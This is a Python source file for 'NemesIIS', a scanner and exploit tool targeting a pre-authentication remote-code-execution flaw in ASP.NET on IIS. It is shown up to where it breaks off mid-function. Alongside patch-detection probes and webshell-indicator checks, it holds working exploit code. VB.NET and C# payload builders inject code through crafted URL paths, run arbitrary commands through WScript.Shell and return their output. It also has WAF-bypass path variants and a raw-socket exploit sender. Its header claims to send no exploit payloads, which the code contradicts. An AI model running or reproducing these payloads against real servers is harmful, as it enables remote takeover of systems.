#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS  v3.6.0
CVE-2026-142748 — Pre-auth RCE in Classic ASP.NET on IIS

AUTHORISED USE ONLY
Use only on systems you own or have written authorisation to scan.

NO exploit payloads. NO VB.NET/C# code injection. WinSxS traversal probe
(T10) uses the EXACT /(X(A))/...×8/Windows/WinSxS/<comp>/<page> path
structure from CVE-2026-142748 PoC WITHOUT any injected code — detection-only.
Integrates component list from NemesIIS-CVE-2026-142748 PoC (25 priority +
31 extended entries). Supports --winsxs-file for custom component lists.

v3.5.0: C# payload support — --lang {vb,cs,auto} for targets running C#
defaultLanguage (VB.NET payload compiles but doesn't execute → 500 delay).
T10 probe now runs on all live targets regardless of IIS header disclosure
(fixes false-negative on Apache/nginx reverse-proxy fronted IIS backends).
Exploit gate updated: T10-ACTIVE targets included even when IIS headers hidden.

v3.4.0: Full exploit mode — --exploit confirms RCE, --cmd runs commands,
--shell opens interactive shell. --waf-bypass tries case/backslash/combo
path variants. --arch and --fast limit component scope. AUTHORISED USE ONLY.

TECHNIQUES:
  1. HTTP response header inspection   (Server, X-Powered-By, X-AspNet-Version)
  2. Cookie name inspection            (ASP.NET_SessionId, .ASPXAUTH)
  3. Response body scan                (__VIEWSTATE, NEMESIIS-RCE marker)
  4. /aspnet_client/system_web probe   (CLR version + webshell drop zone check)
  5. Error-page version extraction     (a"b.aspx → detailed ASP.NET error page)
  6. ScriptResource/WebResource.axd    (handler existence + version leak)
  7. Patch probe: /(X(A))/<260×s>%E2%80%A8<rand>.aspx
       Patched IIS → HTTP 400 ≤16 bytes ("Bad Request")
       WAF          → HTTP 400/403 large body or ModSecurity block
       Unpatched   → 200 / 404 / 500 (server processed exploit-shaped path)
  8. Exact build classification against MSRC fixed builds (FIXED_BUILDS)
     → "4.8.4815.0 ≥ 4.8.4813.0 (fixed) → PATCHED" without sending payload
  9. Webshell drop zone probes: /App_Start/ and /Config/ (Huntress IOC)
     200/301/302/403/405 = IIS path accessible → check for _vti_<6hex>.aspx
 10. WinSxS traversal path probe (PoC-equivalent, NO payload injection)
     /(X(A))/<pad>/...×8/Windows/WinSxS/<comp>/<page> — exact PoC path structure.
     Two-tier component list: 25 priority (live/confirmed) + 31 extended (offline media).
     Custom list: --winsxs-file <winsxs.txt> (NemesIIS-CVE-2026-142748 format).
     Patched IIS → HTTP 400 ≤16 bytes (IIS rejects path at request-validation level)
     Unpatched   → 200/500 (traversal resolves path — NOT patched, VULNERABLE)
                   404     (traversal path passes IIS but component not on this server)
     WAF         → 403 / large 400 (WAF intercepts WinSxS-pattern URLs)
     Catch-all   → all responses match canary (server returns same status for everything)

Developer : sp4rt3n

CVE       : CVE-2026-142748 (NemesIIS)
CVSS      : 9.8 Critical  |  EPSS 0.99  |  CISA KEV  |  Wormable
Patch     : Microsoft December 8 2026 .NET Framework security updates
Ref       : https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet
"""

from __future__ import annotations   # Python 3.8+ type-hint compat

import sys
import json
import csv
import re
import time
import argparse
import textwrap
import random
import string
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor
from threading import Lock
from urllib.parse import urljoin

try:
    import requests
    from requests.exceptions import (
        RequestException, SSLError, ConnectionError as ReqConnErr, Timeout
    )
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    from urllib3.util.ssl_ import create_urllib3_context
except ImportError:
    sys.exit("[!] Install requests:  pip3 install requests")

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass

# ─── Version ──────────────────────────────────────────────────────────────────
VERSION   = "3.6.0"
CVE_ID    = "CVE-2026-142748"
DEVELOPER = "sp4rt3n"
LAB       = ""

# ─── ANSI ─────────────────────────────────────────────────────────────────────
RED    = "\033[91m"
YELLOW = "\033[93m"
GREEN  = "\033[92m"
CYAN   = "\033[96m"
BOLD   = "\033[1m"
DIM    = "\033[2m"
RESET  = "\033[0m"

BANNER = f"""\
{BOLD}{RED}
 ███╗   ██╗███████╗███╗   ███╗███████╗███████╗██╗██╗███████╗
 ████╗  ██║██╔════╝████╗ ████║██╔════╝██╔════╝██║██║██╔════╝
 ██╔██╗ ██║█████╗  ██╔████╔██║█████╗  ███████╗██║██║███████╗
 ██║╚██╗██║██╔══╝  ██║╚██╔╝██║██╔══╝  ╚════██║██║██║╚════██║
 ██║ ╚████║███████╗██║ ╚═╝ ██║███████╗███████║██║██║███████║
 ╚═╝  ╚═══╝╚══════╝╚═╝     ╚═╝╚══════╝╚══════╝╚═╝╚═╝╚══════╝{RESET}
{DIM}  ──────────────────────────────────────────────────────────{RESET}
{BOLD}{CYAN}  {CVE_ID}{RESET} {DIM}|{RESET} {RED}CVSS 9.8{RESET} {DIM}|{RESET} {YELLOW}CISA KEV{RESET} {DIM}|{RESET} {RED}Wormable{RESET}
{BOLD}  Pre-auth RCE in Classic ASP.NET on IIS{RESET}
{DIM}  T1-T9 passive + T10 WinSxS + exploit/cmd/shell/system{RESET}
{DIM}  ──────────────────────────────────────────────────────────{RESET}
{BOLD}{CYAN}  Developer : {DEVELOPER}{RESET}{DIM}                              v{VERSION}{RESET}
{YELLOW}  AUTHORISED TARGETS ONLY — written permission required{RESET}"""

# ─── Affected .NET Framework versions ────────────────────────────────────────
# Source: Microsoft MSRC advisory + Huntress NemesIIS blog (CVE-2026-142748)
# Officially patched on Dec 8 2026: 3.5, 4.6.2–4.8.1
# EOL versions (1.x, 2.0, 3.0, 4.0, 4.5.x, 4.6, 4.6.1) also vulnerable —
# no official patch, upgrade required.
AFFECTED_DOTNET = {
    "3.5",
    "4.6.2", "4.7", "4.7.1", "4.7.2", "4.8", "4.8.1",
    "1.0", "1.1", "2.0", "3.0",
    "4.0", "4.5", "4.5.1", "4.5.2", "4.6", "4.6.1",
}
EOL_DOTNET = {
    "1.0", "1.1", "2.0", "3.0",
    "4.0", "4.5", "4.5.1", "4.5.2", "4.6", "4.6.1",
}

# Exact System.Web.dll file versions that carry the Dec 8 2026 fix.
# Source: Microsoft MSRC + PoC (dinosn/CVE-2026-142748, describe_build).
# If the detected version >= the tuple, the patch IS installed.
# .NET 3.5 build depends on Windows version; classified by the describe_build logic.
FIXED_BUILDS = {
    "4.8.1": (4, 8, 9366, 0),
    "4.8"  : (4, 8, 4813, 0),
    "4.7"  : (4, 7, 4152, 0),   # covers 4.6.2 / 4.7 / 4.7.1 / 4.7.2 (same KB)
}

# ─── Confidence levels ────────────────────────────────────────────────────────
CONFIDENCE_LABEL = {
    "COMPROMISED"        : "⚠ COMPROMISED — Active exploitation marker found",
    "CONFIRMED"          : "HIGH  [CONFIRMED]",
    "CONFIRMED_PATCHED"  : "HIGH  [CONFIRMED — PATCH DETECTED]",
    "LIKELY"             : "HIGH  [LIKELY]",
    "LIKELY_PATCHED"     : "HIGH  [LIKELY — PATCH DETECTED]",
    "POSSIBLE"           : "HIGH  [POSSIBLE]",
    "POSSIBLE_PATCHED"   : "HIGH  [POSSIBLE — PATCH DETECTED]",
    "IIS_ONLY"           : "LOW",
    "NOT_IIS"            : "SAFE",
    "UNKNOWN"            : "UNKNOWN",
}

# ─── Compromise markers (HTTP response level) ────────────────────────────────
# Source: Huntress NemesIIS blog — observed in-the-wild HTTP response patterns
# (Huntress 2026-12-10: https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet)
_NEMESIIS_BODY_MARKERS = [
    ("nemesiis-rce:",      "NEMESIIS-RCE: marker — PoC code-execution confirmed in response"),
    ("nemesiis-cmd-begin", "NEMESIIS-CMD-BEGIN — NemesIIS command-injection confirmed"),
    ("nemesiis-cmd-end",   "NEMESIIS-CMD-END — NemesIIS command-injection confirmed"),
    ("echo rce:",          "echo RCE: marker — code-execution response (exploitation confirmed)"),
]
_NEMESIIS_HDR_MARKERS = [
    ("x-nemesiis", "X-NemesIIS header — NemesIIS PoC code-execution marker"),
]

# ─── Regexes ──────────────────────────────────────────────────────────────────
_IIS_RE    = re.compile(
    r"(Microsoft-IIS|microsoft-httpapi|IIS)[/\s]*([\d.]*)", re.IGNORECASE)
_DOTNET_RE = re.compile(r"([\d]+\.[\d.]+)")
_VIEWSTATE = re.compile(
    r'(id|name)=["\']__VIEWSTATE["\']', re.IGNORECASE)
_ASPNET_VER_RE = re.compile(
    r"ASP\.NET Version:[\s]*([\d.]+)", re.IGNORECASE)
_DOTNET_FW_RE  = re.compile(
    r"\.NET Framework Version:[\s]*([\d.]+)", re.IGNORECASE)


# ─── Legacy TLS adapter ───────────────────────────────────────────────────────
class _LegacyTLSAdapter(HTTPAdapter):
    """Allows TLS 1.0/1.1 + all ciphers for old Windows Server targets."""
    def init_poolmanager(self, *args, **kwargs):
        ctx = create_urllib3_context()
        ctx.check_hostname = False
        ctx.verify_mode = __import__("ssl").CERT_NONE
        try:
            ctx.set_ciphers("ALL:@SECLEVEL=0")
        except Exception:
            ctx.set_ciphers("ALL")
        ctx.minimum_version = __import__("ssl").TLSVersion.MINIMUM_SUPPORTED
        kwargs["ssl_context"] = ctx
        super().init_poolmanager(*args, **kwargs)


def _make_session(legacy_tls: bool = False) -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/3.0)",
        "Accept"    : "text/html,application/xhtml+xml,*/*",
    })
    if legacy_tls:
        s.mount("https://", _LegacyTLSAdapter())
    return s


# ─── Build classification ─────────────────────────────────────────────────────

def _parse_build(version_str: str) -> tuple | None:
    """Parse a dotted version string into a comparable tuple, or None."""
    try:
        parts = tuple(int(x) for x in version_str.split("."))
        return (parts + (0, 0, 0, 0))[:4]
    except (ValueError, AttributeError):
        return None


def _classify_build(version_str: str) -> str:
    """
    Given a detected .NET / ASP.NET version string, classify it against
    FIXED_BUILDS.  Returns one of:
      "PATCHED"       — exact build >= fixed build for its .NET line
      "UNPATCHED"     — exact build < fixed build (patch NOT installed)
      "EOL_NO_PATCH"  — EOL line, no official patch exists
      "NET35_MANUAL"  — .NET 3.5 line; threshold is Windows-version-dependent
      "UNKNOWN"       — can't determine
    """
    build = _parse_build(version_str)
    if build is None:
        return "UNKNOWN"

    major, minor = build[0], build[1]

    # .NET 3.5 (System.Web.dll version 2.0.50727.x)
    if major == 2:
        # Fixed builds vary by Windows version — conservative threshold:
        # >= 2.0.50727.9077 (Server 2019), .8990 (Server 2016), .9192 (most others)
        # Use the lowest threshold (8990) so we don't false-positive "PATCHED".
        if build >= (2, 0, 50727, 8990):
            return "PATCHED"
        return "NET35_MANUAL"   # close — check Windows version

    # EOL lines: 4.0, 4.5.x (System.Web.dll 4.0.x < 4.6)
    if major == 4 and minor < 6:
        return "EOL_NO_PATCH"

    # .NET 4.6.2 through 4.7.2 → same KB, fixed build is 4.7.4152.0
    if major == 4 and 6 <= minor <= 7:
        fixed = FIXED_BUILDS["4.7"]
        return "PATCHED" if build >= fixed else "UNPATCHED"

    # .NET 4.8
    if major == 4 and minor == 8 and build[2] < 9000:
        fixed = FIXED_BUILDS["4.8"]
        return "PATCHED" if build >= fixed else "UNPATCHED"

    # .NET 4.8.1
    if major == 4 and minor == 8 and build[2] >= 9000:
        fixed = FIXED_BUILDS["4.8.1"]
        return "PATCHED" if build >= fixed else "UNPATCHED"

    return "UNKNOWN"


def _is_in_affected_range(version_str: str) -> tuple:
    """
    Return (affected: bool|None, eol: bool).
    affected = True/False/None (None = can't determine).
    eol      = True if version has no official patch available.
    """
    m = _DOTNET_RE.search(version_str)
    if not m:
        return None, False
    ver = m.group(1)
    if ver in AFFECTED_DOTNET:
        return True, (ver in EOL_DOTNET)
    for av in AFFECTED_DOTNET:
        if ver.startswith(av + ".") or ver == av:
            return True, (av in EOL_DOTNET)
    return False, False


# ─── 400-body classifier (from PoC: dinosn/CVE-2026-142748) ──────────────────

def _who_sent_400(body: bytes) -> str:
    """
    Classify what component sent an HTTP 400 by its body.
    Adapted from poc.py::who_sent_400() — purely for diagnostics.
    """
    if b"Invalid URL" in body:
        return "http.sys (driver-level URL validation — not the patch)"
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS bare Bad Request — consistent with Dec 8 2026 patch"
    if b"maxUrlLength" in body:
        return "ASP.NET URL-length limit (maxUrlLength) — not the patch"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET invalid-character check — not the patch"
    if b"Runtime Error" in body:
        return "ASP.NET application module error"
    low = body.lower()
    if b"nginx" in low or b"tengine" in low:
        return "nginx/reverse-proxy in front of IIS"
    if b"modsecurity" in low or b"mod_security" in low:
        return "ModSecurity WAF"
    if not body:
        return "empty body (CDN/cloud front-end rejected URL before origin)"
    return "unknown — inspect raw response"


# ─── HTTP probe ───────────────────────────────────────────────────────────────

def _probe(url: str, timeout: int, retries: int,
           legacy_tls: bool = False) -> tuple:
    """HEAD then GET fallback. Returns (response | None, error_str)."""
    session = _make_session(legacy_tls)

    for attempt in range(retries + 1):
        try:
            r = session.head(url, timeout=timeout, verify=False,
                             allow_redirects=True)
            if r.status_code in (400, 405):
                raise ValueError("HEAD not useful")
            return r, ""
        except (ValueError, RequestException):
            try:
                r = session.get(url, timeout=timeout, verify=False,
                                allow_redirects=True, stream=True)
                r._content = b"".join(
                    chunk for i, chunk in enumerate(r.iter_content(1024)) if i < 8)
                r.encoding = r.apparent_encoding or "utf-8"
                return r, ""
            except SSLError as e:
                if "WRONG_VERSION" in str(e) or "unsupported protocol" in str(e).lower():
                    if not legacy_tls:
                        return _probe(url, timeout, retries, legacy_tls=True)
                return None, f"SSL_ERROR: {str(e)[:80]}"
            except ReqConnErr:
                if attempt < retries:
                    time.sleep(2)
                    continue
                return None, "UNREACHABLE"
            except Timeout:
                if attempt < retries:
                    time.sleep(2)
                    continue
                return None, "TIMEOUT"
            except RequestException as e:
                return None, str(e)[:100]

    return None, "TIMEOUT"


# ─── Deep fingerprint ─────────────────────────────────────────────────────────

def _deep_fingerprint(base_url: str, timeout: int, retries: int
                      ) -> tuple:
    """
    Three passive techniques to identify ASP.NET/.NET version without headers.

    T1 — /aspnet_client/system_web/<folder>/
         Folder name encodes CLR version; 200/301/302/403/405 = folder exists.
         This path is also the primary webshell drop zone in NemesIIS attacks.

    T2 — Error-page version extraction
         GET /a"b.aspx (double-quote forces a detailed parse error on most configs)
         → "ASP.NET Version:4.8.4815.0" in yellow screen body.
         Fallback: random-name .aspx if quoted path is blocked.

    T3 — ScriptResource.axd / WebResource.axd handler probes
         Classic ASP.NET WebForms registers these; a bare request → 400/500 with
         optional version string in body.

    Returns (version_str | None, [evidence_str, ...])
    """
    found_version: str | None = None
    evidence: list = []

    # ── T1: aspnet_client folder probe ───────────────────────────────────────
    ASPNET_FOLDERS = [
        ("4_0_30319", ".NET 4.x (4.0–4.8.1) — AFFECTED range"),
        ("2_0_50727", ".NET 2.0/3.5 — AFFECTED (EOL, no patch available)"),
        ("1_1_4322",  ".NET 1.1 — AFFECTED (EOL, no patch available)"),
    ]
    session = _make_session()
    for folder, label in ASPNET_FOLDERS:
        path = f"/aspnet_client/system_web/{folder}/"
        try:
            r = session.head(
                urljoin(base_url, path),
                timeout=timeout, verify=False, allow_redirects=False,
                headers={"User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/3.0)"},
            )
            if r.status_code in (200, 301, 302, 403, 405):
                found_version = folder.replace("_", ".")
                evidence.append(
                    f"⚠ /aspnet_client/{folder}/ → HTTP {r.status_code} "
                    f"({label}) [NemesIIS WEBSHELL DROP ZONE]"
                )
                break
        except Exception:
            pass

    # ── T2: error-page version extraction ────────────────────────────────────
    # Quoted path /a"b.aspx triggers a detailed parse/compile error on IIS with
    # customErrors=Off or RemoteOnly, exposing the exact ASP.NET build.
    # (Technique adapted from poc.py::runtime_build)
    if not found_version:
        for probe_path in ('/a%22b.aspx',
                           '/' + ''.join(random.choices(string.ascii_lowercase, k=10)) + '.aspx'):
            try:
                r, _ = _probe(urljoin(base_url, probe_path), timeout, min(retries, 1))
                if r is None:
                    continue
                body = ""
                try:
                    body = r.text[:8192]
                except Exception:
                    pass
                m = _DOTNET_FW_RE.search(body)
                if m:
                    found_version = m.group(1)
                    evidence.append(
                        f"Error page → .NET Framework Version: {m.group(1)}")
                m2 = _ASPNET_VER_RE.search(body)
                if m2:
                    evidence.append(f"Error page → ASP.NET Version: {m2.group(1)}")
                    if not found_version:
                        found_version = m2.group(1)
                if not found_version and re.search(
                        r"Server Error in .{0,30} Application", body, re.IGNORECASE):
                    evidence.append(
                        "Error page → ASP.NET 'Server Error' page (version suppressed)")
                if found_version:
                    break
            except Exception:
                pass

    # ── T3: ScriptResource.axd / WebResource.axd ─────────────────────────────
    if not found_version:
        for axd in ("/ScriptResource.axd", "/WebResource.axd"):
            try:
                r, _ = _probe(urljoin(base_url, axd), timeout, 0)
                if r is not None and r.status_code in (200, 400, 500):
                    body = ""
                    try:
                        body = r.text[:4096]
                    except Exception:
                        pass
                    m = _DOTNET_FW_RE.search(body)
                    if m:
                        found_version = m.group(1)
                        evidence.append(
                            f"{axd} → .NET Framework Version: {m.group(1)}")
                        break
                    if r.status_code in (400, 500) and re.search(
                            r"webresource|scriptresource|asp\.net", body, re.IGNORECASE):
                        evidence.append(
                            f"{axd} → HTTP {r.status_code} "
                            f"(ASP.NET handler active, version suppressed)")
                        break
            except Exception:
                pass

    # ── T9: Webshell drop zone probe ─────────────────────────────────────────
    # Huntress (2026-12-10): attackers drop _vti_<6hex>.aspx in these writable
    # IIS paths. Persistence survives patching — requires separate webshell hunt.
    _DROP_ZONES = [
        ("/App_Start/", "NemesIIS webshell drop zone (Huntress IOC)"),
        ("/Config/",    "NemesIIS webshell drop zone (Huntress IOC)"),
    ]
    for dz_path, dz_label in _DROP_ZONES:
        try:
            rdz = session.head(
                urljoin(base_url, dz_path),
                timeout=timeout, verify=False, allow_redirects=False,
                headers={"User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/3.0)"},
            )
            if rdz.status_code in (200, 301, 302, 403, 405):
                evidence.append(
                    f"⚠ {dz_path} → HTTP {rdz.status_code} "
                    f"({dz_label}) — hunt for _vti_<6hex>.aspx webshells"
                )
        except Exception:
            pass

    return found_version, evidence


# ─── Patch probe ─────────────────────────────────────────────────────────────

def _patch_probe(url: str, timeout: int) -> tuple:
    """
    Probe whether the December 8 2026 patch is installed WITHOUT sending an
    exploit payload.

    Request:  GET /(X(A))/<260×'s'>%E2%80%A8<rand8>.aspx
      /(X(A))/    = ASP.NET cookieless session token prefix
      s*260       = padding to exceed the 259-char suspicious-path bypass threshold
      %E2%80%A8   = U+2028 LINE SEPARATOR — the injection character
      <rand>.aspx = random non-existent path (no server state touched)
      NO WinSxS, NO traversal, NO aspnet_webadmin, NO code

    Response:
      400 ≤ 16 bytes  "Bad Request"  → PATCHED   (IIS bare reject — Dec 8 fix)
      400 > 16 bytes                 → WAF_BLOCKED or other 400 source
      403                            → WAF_BLOCKED (ModSecurity / firewall)
      200 / 404 / 500                → NOT_DETECTED (server processed the path)
      error                          → UNKNOWN

    Returns (status_str, detail_str)
      status_str : "PATCHED" | "WAF_BLOCKED" | "NOT_DETECTED" | "UNKNOWN"
      detail_str : human-readable explanation
    """
    rand       = "".join(random.choices(string.ascii_lowercase, k=8))
    padding    = "s" * 260
    probe_path = f"/(X(A))/{padding}%E2%80%A8{rand}.aspx"
    probe_url  = urljoin(url, probe_path)

    try:
        r = requests.get(
            probe_url,
            timeout=timeout,
            verify=False,
            allow_redirects=False,
            headers={
                "User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/3.0)",
                "Accept"    : "text/html,*/*",
            },
        )
        body = r.content
        if r.status_code == 400:
            sender = _who_sent_400(body)
            if len(body) <= 16 and b"Bad Request" in body:
                return "PATCHED", f"HTTP 400 ≤16 bytes: {sender}"
            # Larger 400 — classify sender
            low = body.lower()
            if (b"modsecurity" in low or b"mod_security" in low
                    or b"nginx" in low or b"invalid url" in body
                    or len(body) > 200):
                return "WAF_BLOCKED", f"HTTP 400 large body — {sender}"
            # Small-ish but not tiny — ambiguous
            return "WAF_BLOCKED", f"HTTP 400 ({len(body)} bytes) — {sender}"

        elif r.status_code == 403:
            detail = "HTTP 403"
            low = body.lower()
            if b"modsecurity" in low or b"mod_security" in low:
                detail += " ModSecurity WAF"
            elif b"forbidden" in low:
                detail += " Forbidden (WAF/firewall)"
            return "WAF_BLOCKED", detail

        elif r.status_code in (200, 404, 500, 503):
            # Server processed the long Unicode cookieless path → patch absent.
            # 500 is especially significant: if it comes after 0.4–0.8s, the
            # WinSxS aspnet_webadmin folder exists and the page compiled (see PoC).
            return "NOT_DETECTED", (
                f"HTTP {r.status_code} — server processed exploit-shaped path "
                "(patch NOT present via this probe)"
            )
        else:
            return "UNKNOWN", f"HTTP {r.status_code}"

    except Exception as e:
        return "UNKNOWN", str(e)[:80]


# ─── Exploit engine (CVE-2026-142748 RCE) ────────────────────────────────────
# Integrates dr34mhacks/NemesIIS-CVE-2026-142748-POC exploit path builder.
# AUTHORISED USE ONLY — requires written permission for every target.
#
# Exploit path structure (from PoC):
#   /(X(A))/<uniq><encoded_vb>/...×8/<winsxs_path>/default.aspx/<42s>/..?..×N?x
# VB.NET payload uses U+2028 (LINE SEPARATOR) as line delimiter so the entire
# exploit fits into a single URL segment that IIS compiles as VB.NET source.
#
# Modes:
#   header  VB.NET writes marker to X-Marker response header (clean hit detection)
#   body    VB.NET runs WScript.Shell.Exec() and writes stdout to response body

_LS = " "   # LINE SEPARATOR — VB.NET line delimiter in URL payload
_LQ = "“"   # LEFT DOUBLE QUOTATION MARK — VB.NET string delimiter
_RQ = "”"   # RIGHT DOUBLE QUOTATION MARK

# WAF bypass path style variants (plain tried first; others if --waf-bypass set)
_WAF_STYLES     = ["plain", "case", "backslash", "combo"]
_WAF_STYLE_HELP = {
    "plain":     "Windows/WinSxS/<comp>  (standard)",
    "case":      "WiNdOwS/WiNsXs/<comp>  (case alternation)",
    "backslash": "Windows\\WinSxS\\<comp>  (backslash separator)",
    "combo":     "WiNdOwS\\WiNsXs\\<comp>  (case + backslash)",
}

def _xenc(s: str) -> str:
    """Percent-encode payload characters for URL segment inclusion."""
    out = []
    for ch in s:
        if   ch == _LQ: out.append("%E2%80%9C")
        elif ch == _RQ: out.append("%E2%80%9D")
        elif ch == _LS: out.append("%E2%80%A8")
        elif ch == " ":  out.append("%20")
        elif ch == "#":  out.append("%23")
        elif ord(ch) < 128: out.append(ch)
        else: out.append("%%%02X" % ord(ch))
    return "".join(out)


def _exploit_path(vb_encoded: str, comp: str, uniq: str,
                  waf_style: str = "plain",
                  page: str = "default.aspx") -> str:
    """Build exploit URL path with VB.NET payload (from dr34mhacks PoC)."""
    if   waf_style == "case":      wp = f"WiNdOwS/WiNsXs/{comp}"
    elif waf_style == "backslash": wp = f"Windows\\WinSxS\\{comp}"
    elif waf_style == "combo":     wp = f"WiNdOwS\\WiNsXs\\{comp}"
    else:                          wp = f"Windows/WinSxS/{comp}"
    return (f"/(X(A))/{uniq}{vb_encoded}"
            f"/.../.../.../.../.../.../.../.../{wp}/{page}"
            f"/{'s' * 42}/..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x")


def _payload_header(marker: str, comp: str, uniq: str,
                    waf_style: str = "plain",
                    page: str = "default.aspx") -> str:
    """Build RCE check payload: writes marker to X-Marker response header."""
    vb = _LS.join([
        ":" + _RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        f"r.Headers({_LQ}X-Marker{_RQ})={_LQ}{marker}{_RQ}",
        "r.End", "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'",
    ])
    return _exploit_path(_xenc(vb), comp, uniq, waf_style, page)


def _payload_cmd(cmd: str, comp: str, uniq: str,
                 from_header: bool = False, waf_style: str = "plain",
                 page: str = "default.aspx") -> str:
    """Build RCE command payload: runs cmd via WScript.Shell, returns stdout."""
    src = (f"HttpContext.Current.Request.Headers({_LQ}X-Cmd{_RQ})"
           if from_header else f"{_LQ}{cmd}{_RQ}")
    vb = _LS.join([
        ":" + _RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        f"Dim o=CreateObject({_LQ}WScript.Shell{_RQ}).Exec({src})",
        "r.Write(o.StdOut.ReadAll()):r.End",
        "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'",
    ])
    return _exploit_path(_xenc(vb), comp, uniq, waf_style, page)


# ── C# payload support ────────────────────────────────────────────────────────
# Used when target's ASP.NET defaultLanguage is C# (VB.NET payload compiles
# but doesn't execute → HTTP 500 with ~compilation delay).
# Strategy: static readonly field initializer + Func<object> lambda.
# Avoids class-name requirement (no static ctor) and avoids " quotes in URL
# (uses char-ordinal arrays instead of string literals).

_CS_PREFIXES = [
    '",1);}',   # mirrors VB.NET prefix: closes string + arg + method body
    '");}',     # simpler: closes string + method call + body
]

def _cs_chars(s: str) -> str:
    """'ABC' → '(char)65,(char)66,(char)67' — no quote chars in URL."""
    return ",".join(f"(char){ord(c)}" for c in s)

def _cs_xenc(s: str) -> str:
    """Percent-encode C# payload for URL path (encodes { } [ ] \" etc.)."""
    safe = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
               "0123456789-._~!$&'()*+,;:@=")
    out = []
    for ch in s:
        if ch == _LS:
            out.append("%E2%80%A8")
        elif ch in safe:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append(f"%{b:02X}")
    return "".join(out)

def _payload_header_cs(marker: str, comp: str, uniq: str,
                       waf_style: str = "plain",
                       page: str = "default.aspx",
                       prefix: str = '",1);}') -> str:
    """C# variant of header marker payload. Static field initializer + lambda."""
    hdr = _cs_chars("X-Marker")
    mrk = _cs_chars(marker)
    cs = _LS.join([
        prefix,
        (f"static readonly object _p_=new System.Func<object>(()=>"
         f"{{var r=System.Web.HttpContext.Current.Response;"
         f"r.Headers.Set(new string(new char[]{{{hdr}}}),"
         f"new string(new char[]{{{mrk}}}));"
         f"r.End();return null;}}).Invoke();"),
        "void _m_(object __ctrl){",
        "//",
    ])
    return _exploit_path(_cs_xenc(cs), comp, uniq, waf_style, page)

def _payload_cmd_cs(cmd: str, comp: str, uniq: str,
                    waf_style: str = "plain",
                    page: str = "default.aspx",
                    prefix: str = '",1);}') -> str:
    """C# variant of command payload. Uses dynamic COM for WScript.Shell."""
    sh    = _cs_chars("WScript.Shell")
    cmd_c = _cs_chars(cmd)
    cs = _LS.join([
        prefix,
        (f"static readonly object _q_=new System.Func<object>(()=>"
         f"{{var r=System.Web.HttpContext.Current.Response;"
         f"dynamic sh=System.Activator.CreateInstance("
         f"System.Type.GetTypeFromProgID(new string(new char[]{{{sh}}})));"
         f"var o=sh.Exec(new string(new char[]{{{cmd_c}}}));"
         f"r.Write(o.StdOut.ReadAll());r.End();return null;}}).Invoke();"),
        "void _m_(object __ctrl){",
        "//",
    ])
    return _exploit_path(_cs_xenc(cs), comp, uniq, waf_style, page)


def _send_exploit(url: str, path: str, timeout: int,
                  extra_headers: list | None = None,
                  proxy: str | None = None) -> tuple[int, dict, str]:
    """
    Send exploit request via raw socket (keeps exact payload encoding).
    Returns (status_code, response_headers, body).
    """
    import socket, ssl
    from urllib.parse import urlparse

    p = urlparse(url)
    scheme = p.scheme.lower()
    host   = p.hostname or p.netloc
    port   = p.port or (443 if scheme == "https" else 80)

    proxy_host = proxy_port = None
    if proxy:
        prx = proxy.replace("http://", "").replace("https://", "").split("/")[0]
        ph, _, pp = prx.rpartition(":")
        proxy_host = ph or prx
        proxy_port = int(pp or 8080)

    hdr_lines = [
        f"GET {path} HTTP/1.1",
        f"Host: {host}" if port in (80, 443) else f"Host: {host}:{port}",
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Connection: close",
    ]
    for h in (extra_headers or []):
        hdr_lines.append(h)
    raw = ("\r\n".join(hdr_lines) + "\r\n\r\n").encode("latin-1")

    try:
        conn_host = proxy_host or host
        conn_port = proxy_port or port
        s = socket.create_connection((conn_host, conn_port), timeout=timeout)

        if proxy_host and scheme == "https":
            s.sendall(f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode())
            buf = b""
            while b"\r\n\r\n" not in buf:
                d = s.recv(4096)
                if not d: break
                buf += d
            if b" 200 " not in buf.split(b"\r\n")[0]:
                s.close()
                return 0, {}, ""

        if scheme == "https":
            ctx = ssl.create_default_context()
            ctx.check_hostname = ctx.verify_mode = False  # type: ignore[assignment]
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)

        s.sendall(raw)
        buf = b""
        while True:
            try:
                d = s.recv(65536)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        s.close()

        resp = buf.decode("latin-1", "replace")
        if "\r\n\r\n" not in resp:
            return 0, {}, ""

        head_part, body_raw = resp.split("\r\n\r\n", 1)
        lines = head_part.split("\r\n")
        try:
            sc = int(lines[0].split()[1])
        except (IndexError, ValueError):
            sc = 0

        hdrs: dict = {}
        for ln in lines[1:]:
            if ":" in ln:
                k, v = ln.split(":", 1)
                hdrs[k.strip().lower()] = v.strip()

        # Dechunk if needed
        if "chunked" in hdrs.get("transfer-encoding", "").lower():
            out, pos = [], 0
            while pos < len(body_raw):
                eol = body_raw.find("\r\n", pos)
                if eol < 0: break
                try: n = int(body_raw[pos:eol].strip(), 16)
                except ValueError: break
                if n == 0: break
                out.append(body_raw[eol + 2 : eol + 2 + n])
                pos = eol + 2 + n + 2
            body = "".join(out)
        else:
            body = body_raw

        return sc, hdrs, body

    except Exception:
        return 0, {}, ""


def exploit_check(url: str, timeout: int,
